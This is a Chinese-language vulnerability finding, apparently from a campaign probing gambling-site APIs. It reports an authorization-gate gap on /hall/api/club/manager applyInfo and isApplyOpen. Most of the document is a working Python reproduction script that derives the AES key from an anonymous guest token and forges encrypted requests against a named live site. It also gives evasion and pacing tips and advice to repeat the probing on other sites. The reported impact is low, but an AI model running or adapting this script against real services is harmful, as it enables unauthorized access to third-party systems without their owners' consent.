# /hall/api/club/manager 门位不齐：applyInfo / isApplyOpen 绕过 41150 站点模式门

## 一句话结论

同族博彩站群 `/hall/api/club/manager/*` 命名空间**逐 action 的站点模式门挂载不一致**：
兄弟叶 `info` 被 `41150「现金模式站点不支持俱乐部功能」`兜底，但 `applyInfo`（POST）与 `isApplyOpen`（GET）**不受该门约束**，在零账号（仅站点匿名公开下发的静态 guest token）下即被 club-manager 微服务受理，返回 `200 + X-Env-Go-Biz-Club: 0 + code:1`，吐出「俱乐部申请」的完整内部 DTO 结构。

> 修正既往过度概括：kb#531 / kb#533 得出「club/manager 恒 41150、club 族全线收口」是**按族下的结论**，在 siteCode 1522 上不成立。**要按 action 判，不能按命名空间判。**

## 危害边界（如实，别夸大）

- 回吐对象的主体字段**全为空/0**：`clubName` / `memberAcc` / `clubHost` / `applyRemark` / `approvalTime` / `clubLogo` 均为空串或 0 → **不是他人真实俱乐部数据，无 PII、无手机号/邮箱/银行卡、无主体标识**。
- 真实泄露物 = ①「俱乐部申请」内部 DTO 的**完整字段名与结构**；② 业务阈值 `minMargin=100`、`marginMode` / `totalMargin` 口径；③ 三档 `gameType` 开关骨架。
- 站点级 `isApplyOpen=false`（申请已关闭）⇒ 这是**读面门位缺失**，不是申请流程可用。
- 未投任何写语义业务体（apply / setting / uploadFile / margin / gameRate），未建俱乐部、未改配置。
- 定级 **low**：无主体数据、无 PII、无资金影响。

## 前置条件

1. 零账号 / 零 Cookie / 无会员会话。
2. 只需站点**匿名公开下发**的静态 guest token（只用于派生 k1，非身份载体）：
   `GET /hall/api/gohal/getSysInfo?siteCode=<n>&os_type=4` → 200，`data.token`。
3. 头族：`siteCode:<n>` / `domain:<主站前端域>` / `platformType:5` / `currency:CNY` / `language:zh` / `x-version` / `x-data-mode:chipher` / `Content-Type:text/plain`。
4. **必须直连**（`requests trust_env=False` / `curl --noproxy '*'`）：该类 host 对平台采集代理常 TLS 握手 EOF，走代理 = 全阴性假结论。
5. 只打**同后端 /hall/api 网关**（叶响应带 `X-Env-Go-Biz-*`）；主站前端域打 `/hall/api/*` 会回 SPA 404/310B。
6. 串行 ≥3.2s，单发不重试。

## 复现脚本

```python
#!/usr/bin/env python3
# 依赖：pip install pycryptodome requests
import json, base64, hashlib, uuid, time, requests
from Crypto.Cipher import AES
requests.packages.urllib3.disable_warnings()

HOST   = "https://<api_domain>"        # 同后端 /hall/api 网关，不是主站前端域
SITE   = "<siteCode>"                  # 本例 1522
DOMAIN = "<主站前端域>"                 # 本例 xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn
IV     = b"5421698523412578"
UA     = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

S = requests.Session(); S.trust_env = False; S.verify = False

def k1_of(t):
    return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj, key):
    p = json.dumps(obj, separators=(",", ":")).encode()
    p += b"\x00" * (16 - len(p) % 16)              # ZeroPadding，不是 PKCS7
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(p)).decode()   # 裸 base64

def dec_any(txt, key):
    txt = (txt or "").strip()
    try:
        raw = base64.b64decode(txt.strip('"'))
        p = AES.new(key, AES.MODE_CBC, IV).decrypt(raw)
        i = p.rfind(b"}"); p = p[:i+1] if i >= 0 else p
        return json.loads(p.decode("utf-8", "replace"))
    except Exception as e:
        return {"_decfail": str(e)}

def hdr(mode, token=None):
    h = {"siteCode": SITE, "domain": DOMAIN, "platformType": "5", "currency": "CNY",
         "language": "zh", "x-version": "7.6.53", "devicetype": "PC_Windows",
         "x-device": "0-1", "x-object-id": str(uuid.uuid4()),
         "Origin": "https://" + DOMAIN, "Referer": "https://" + DOMAIN + "/",
         "User-Agent": UA, "Accept": "*/*", "x-data-mode": mode}
    if token: h["token"] = token
    return h

def envs(r):
    return {k: v for k, v in r.headers.items() if k.lower().startswith("x-env")}

def post(path, obj, token):
    K = k1_of(token)
    h = hdr("chipher", token); h["Content-Type"] = "text/plain"
    r = S.post(HOST + path, headers=h, data=enc(obj, K), timeout=25)
    print("[POST]", path, r.status_code, len(r.content), envs(r))
    print("      ", json.dumps(dec_any(r.text, K), ensure_ascii=False)[:600])
    time.sleep(3.2); return r

def get(path, token):
    K = k1_of(token)
    r = S.get(HOST + path, headers=hdr("plain", token), timeout=25)
    print("[GET ]", path, r.status_code, len(r.content), envs(r))
    ct = r.headers.get("Content-Type", "")
    print("      ", json.dumps(dec_any(r.text, K), ensure_ascii=False)[:600]
          if "text/plain" in ct else (r.text or "")[:300])
    time.sleep(3.2); return r

# 0) 匿名取站点静态 guest token（只用于派生 k1）
r = S.get(HOST + "/hall/api/gohal/getSysInfo?siteCode=%s&os_type=4" % SITE,
          headers=hdr("plain"), timeout=25)
TOKEN = json.loads(r.text)["data"]["token"]
print("[token]", TOKEN, "k1=", k1_of(TOKEN).decode()); time.sleep(3.2)

# 1) 阴性对照（先行）：随机 action → 期望 404/9B "Not Found"，无任何 x-env-*
post("/hall/api/club/manager/qRnd%s" % uuid.uuid4().hex[:8], {}, TOKEN)

# 2) 门位基线：兄弟叶被站点模式门兜底 → 期望 200/98B {"errorCode":41150,...}
post("/hall/api/club/manager/info", {}, TOKEN)

# 3) 决定性一发：applyInfo 空体 → 期望 200/768B + X-Env-Go-Biz-Club:0 + code:1 完整申请 DTO
post("/hall/api/club/manager/applyInfo", {}, TOKEN)

# 4) 第二条不受门约束的读叶 → 期望 200/108B 密文，解 {"code":1,"data":{"isApplyOpen":false}}
get("/hall/api/club/manager/isApplyOpen", TOKEN)

# 5) 建议补发（本条未闭环项）：token 头整字段删除后重打 applyInfo
#    200+code:1 且仍带 X-Env-Go-Biz-Club ⇒ 真零凭据；否则降档为「依赖 guest token」
r = S.post(HOST + "/hall/api/club/manager/applyInfo",
           headers={k: v for k, v in hdr("chipher").items() if k != "token"},
           data=enc({}, k1_of(TOKEN)), timeout=25)
print("[POST] applyInfo (NO token header)", r.status_code, len(r.content), envs(r))
```

## 实测回显（siteCode 1522）

| # | 请求 | 回显 | 读法 |
|---|---|---|---|
| 1 | `POST /hall/api/club/manager/qRnd136605z9x`（同头族同密文体） | `404 / 9B` `Not Found`，**无任何 x-env-*** | 逐 action 注册，排除通配放行 / 伪 200 |
| 2 | `POST /hall/api/club/manager/info` | `200 / 98B` `{"errorCode":41150,"code":0,"msg":"现金模式站点不支持俱乐部功能"}` + `X-Env-Go-Biz-Club: 0` | 门位基线：同命名空间**在门**，且证明已穿网关进业务层 |
| 3 | `POST /hall/api/club/manager/applyInfo`（密文空体 `{}`） | `200 / 768B` + `X-Env-Go-Biz-Club: 0`，解密 `{"code":1,"msg":"返回成功","data":{...}}` | **命中：缺门** |
| 4 | `GET /hall/api/club/manager/isApplyOpen` | `200 / 108B` + `X-Env-Go-Biz-Club: 0`，解密 `{"code":1,"data":{"isApplyOpen":false}}` | 第二条不受 41150 门约束的读叶 |

applyInfo 回吐的 DTO（主体字段全空）：

```json
{"code":1,"msg":"返回成功","data":{
  "clubName":"","clubNameStyle":{"fontSizeType":0,"textColor":"","outlineColor":"","isBold":false,"isItalic":false},
  "clubLogo":"","clubLogoIndex":"","logoType":0,"pureLogo":"","memberAcc":"","applyTime":0,"approvalTime":0,
  "clubHost":"","clubSelectDomains":null,"applyRemark":"","marginMode":0,"totalMargin":"0","minMargin":"100",
  "applyResult":0,"applyRejectRemark":"","clubDomainActiveStatus":[],
  "clubGameToggleList":[{"gameType":1,"isOpen":false},{"gameType":2,"isOpen":false},{"gameType":3,"isOpen":false}]}}
```

## 判据（三条同时成立才算命中）

1. HTTP 200 **且** 响应头含 `X-Env-Go-Biz-Club: 0`（只有 200 不足够——网关层 410099 也是 200，但不带 x-env）。
2. 解密后 `code:1`（`msg:"返回成功"`）。
3. `data` 中出现 `clubName` / `clubNameStyle` / `marginMode` / `totalMargin` / `minMargin` / `applyResult` / `clubGameToggleList` 中的多个键。

**必须同时跑阴性对照**：同命名空间随机 action 应为 `404 / 9B` 且无 `x-env-*`。否则无法排除「整段通配放行」。

## 失败时的常见原因（按概率排序）

1. **走了代理** → 该类 host 对平台采集代理 TLS 握手失败（`curl: (35) error:0A000126 unexpected eof`），全阴性。必须 `--noproxy '*'` / `trust_env=False`。
2. **打错域** → 主站前端域 `/hall/api/*` 回 SPA 404/310B；要打同后端 api_domain 网关。
3. **token 头填了随机假值** → 网关设备校验回 `410099「当前设备已被登出」` 且**无任何 x-env 头**。要判「零凭据」应把 token 头**整字段删除**，而不是填假值。
4. **密文体用错** → 本族 chipher 必须 `AES-128-CBC + ZeroPadding + 裸 base64 + Content-Type: text/plain`；用 PKCS7 会落「解析包异常」进不到业务字段校验。
5. **k1 派生错** → 必须是 `md5(token + md5(token).hexdigest())[2:18]`，不是 `md5(token)`、也不是完整 hexdigest。
6. **只发 1 发就下结论** → 必须先有 41150 基线 + 404 对照，才能证明「缺门发生在本叶」。
7. **把 41150 统一当作全族收口** → 见下节，本条正是反例。

## 与既有负面对照的关系（重要）

- **kb#531**（negative，siteCode 8743/1565 族）结论为「`/hall/api/club/manager/{info,setting,apply,uploadFile,queryUnique}` 全 41150」「`{app/pkg/list,gameRate,gameSettingV1,isApplyOpen,logo/settings,contact/list}` 404」。本站在 1522 上实测 **`isApplyOpen` 是 200 有业务数据**、**`applyInfo` 是 200 有完整 DTO** ⇒ 该结论**不能跨站点照搬**，且同一命名空间内 action 之间门位不同。
- **kb#533**（negative）结论「41150 = 站点级「现金模式」产品开关，与 account_type/凭据解耦，club 族全线收口」。前半段在本条同样成立（`info` 确为 41150），但「全线」不成立。
- **kb#571**（siteCode 1932）矩阵中 `club/*` 全 41150 → 同样只是该站该轮的族级观测。

⇒ 复用口径：**拿到 41150 只是「这个叶在门」，不等于「这个命名空间关死」**。对 club/manager 至少逐个探 `info` / `applyInfo` / `isApplyOpen` / `setting` / `apply`，用「200 + x-env + code:1」和「404/9B 无 x-env」两条对照二分。

## 与第二网关 /hall/gameApi/v1/hall/club/* 的区别

同任务的另一条发现（finding 3650）打的是**第二网关** `/hall/gameApi/v1/hall/club/{getClubGameRule,getClubRoomTableList}`，其门是 `71000021` 模块状态门，返回 `gameRule` / `tableList`。本条是**第一网关** `/hall/api/club/manager/*`，被绕过的是 `41150` 现金模式站点门，微服务入口（Go club-manager）与返回体（俱乐部申请对象 vs 游戏/桌台）均不同 ⇒ **独立缺陷，不是重复**。

## 证伪条件（出现任一，本条作废或降档）

1. `applyInfo` 在 **token 请求头整字段删除**后回 `41050` / `410099`，或响应缺 `X-Env-Go-Biz-Club` ⇒ 门缺失依赖 guest token 而非真正零凭据。**（本轮未做，属未闭环项，建议补 1 发）**
2. `/club/manager/qRnd<rand>` 也回 200 且带 `x-env*` ⇒ 逐 action 注册结论失效（实测 404/9B 无 x-env）。
3. `applyInfo` 回吐非空的 `clubName` / `memberAcc` / `clubHost` ⇒ 应升级为他人主体数据读取（实测全空）。
4. `info` 的 41150 在同类请求下不复现 ⇒ 门位差分为假（实测 200/98B 固定文案）。

## 证据落盘

`/root/artex/data/tasks/247/i136605/{s1.py, s2.py, log_1.json, log_2.json}`（log_1 含 S0 getSysInfo / S3 info 41150 / S4 随机 action 404；log_2 含 S9 applyInfo 768B / S10 isApplyOpen 108B）